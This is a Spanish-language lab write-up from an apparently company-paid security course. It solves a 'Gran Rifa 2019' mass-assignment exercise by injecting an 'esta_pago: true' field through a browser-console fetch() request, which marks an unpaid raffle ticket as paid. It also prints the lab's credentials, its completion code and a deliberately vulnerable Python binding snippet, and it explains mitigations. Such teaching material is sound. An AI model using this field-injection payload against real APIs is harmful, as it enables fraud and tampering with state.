![Origen](https://img.shields.io/badge/Origen-Curso%20Empresa-blueviolet)
![Plataforma](https://img.shields.io/badge/Plataforma-softwareseguro.com.ar-informational)
![Módulo](https://img.shields.io/badge/M%C3%B3dulo-II%20IDOR-blue)
![Objetivo](https://img.shields.io/badge/Objetivo-8%20Lab%20Gran%20Rifa%202019-green)
![Categoría](https://img.shields.io/badge/Vulnerabilidad-Mass%20Assignment-critical)

# 🎟️ Objetivo 8 — Laboratorio "Gran Rifa 2019" (Mass Assignment)

> ℹ️ **Nota:** Entrega del **Módulo II** del curso de ciberseguridad pagado por la empresa en la plataforma [softwareseguro.com.ar](https://courses.softwareseguro.com.ar).

---

## 🧠 Enunciado

> *Pudiste acceder a un sistema de rifas en el que tu amigo "John Backus" se anotó y quiere comprar una rifa pero todavía no la pagó y no tiene intenciones de hacerlo. ¿Podrías ayudarlo?*
>
> Usuario: `guido` · Clave: `RIFA_2019`

**Objetivo:** marcar como **pagada** la rifa de **John Backus** sin pagarla.

---

## 🔍 Análisis

Tras loguearse, la app muestra una tabla de rifas con las columnas **Número, Comprador, Vendedor, Está pago**. Cada fila tiene un botón **Editar** que habilita la edición **solo** del campo *Comprador* y cambia a **Guardar**.

Al guardar, el frontend hace:

```http
POST /api/numeros/4/editar/
Content-Type: application/json

{"comprador": "John Backus"}
```

- El `id` interno es **4** (la rifa número 454 de John Backus).
- La UI **solo** expone el campo `comprador`; el campo **`esta_pago`** (columna "Está pago") **no** es editable desde el formulario.

---

## 💥 Explotación — Asignación Masiva (Mass Assignment)

El backend **mapea todos los campos del body JSON directamente al modelo** (patrón típico de *mass assignment*: `Modelo(**request.data)` o un serializer con `fields = '__all__'`). Como el servidor **no filtra** qué campos puede tocar el cliente, basta con **agregar al body un campo que la UI nunca muestra** — `esta_pago` — para que el servidor lo asigne igual.

Replicando la petición de guardado y agregando `esta_pago: true`:

```javascript
// Ejecutado en la consola del navegador, con la sesión del lab
function getCookie(n){const m=document.cookie.match('(^|;)\\s*'+n+'\\s*=\\s*([^;]+)');return m?m.pop():'';}

await fetch('/api/numeros/4/editar/', {
    method: 'POST',
    headers: {
        'Content-Type': 'application/json',
        'X-CSRFToken': getCookie('csrftoken')
    },
    credentials: 'include',
    body: JSON.stringify({ comprador: 'John Backus', esta_pago: true })  // <-- campo inyectado
}).then(r => r.text());
// -> 200  {"estado": "OK"}
```

Al recargar, la rifa **454 (John Backus)** pasa a **"Está pago: Sí"** y aparece el banner de superación.

---

## ✅ Resultado

| Dato | Valor |
|---|---|
| Rifa de John Backus (454) | **Está pago: Sí** (sin pagar) |
| Campo inyectado | `esta_pago: true` |
| **Código de superación** | `ed20b8f11252a75b30d594af897c3aad` |

El juez dio el código por **válido** → laboratorio **Resuelto**. ✅

---

## 📚 ¿Qué es la Asignación Masiva (Mass Assignment)?

**Mass Assignment** (OWASP API6:2019 *Mass Assignment*; relacionada con **CWE-915**) ocurre cuando una aplicación **vincula automáticamente los datos que envía el cliente a las propiedades de un objeto/modelo del dominio sin controlar cuáles de esas propiedades se pueden modificar**.

El riesgo aparece cuando el objeto tiene campos **sensibles o internos** que el usuario **no debería poder setear** (`esta_pago`, `rol`, `es_admin`, `saldo`, `OwnerId`, `TenantId`, `precio`…), pero el binding los acepta igual porque el framework "ata" todo el body de un saque:

```python
# VULNERABLE: ata todo lo que venga en el request
numero.__dict__.update(request.data)      # o Modelo(**request.data), o serializer(fields='__all__')
numero.save()
```

El atacante simplemente **agrega esos campos ocultos al request** (que la UI nunca muestra) y el servidor los persiste. Es una forma de **escalar privilegios / manipular estado** sin tocar la lógica, solo abusando del binding.

> Está emparentada con el IDOR: ambas nacen de **confiar en datos del cliente** sin control del lado del servidor. En el IDOR el cliente controla *qué objeto* toca; en el mass assignment, *qué campos* de ese objeto toca.

---

## 🛡️ Mitigación

- **Allowlist de campos editables** (binding explícito): aceptar **solo** los campos permitidos, nunca "todo el body".
  - En .NET: usar un **DTO/ViewModel** con solo los campos editables, o `[Bind(nameof(Comprador))]` / `[BindNever]` en los sensibles.
  - En DRF (Django): declarar `fields = ['comprador']` explícitos en el serializer (nunca `'__all__'` para entradas), o marcar `read_only_fields`.
- **Separar el modelo de dominio del modelo de entrada** (no bindear directo a la entidad persistida).
- Cambios de estado sensibles (como "marcar pagado") deben pasar por un **endpoint/caso de uso propio** con su autorización, no por un `editar` genérico.
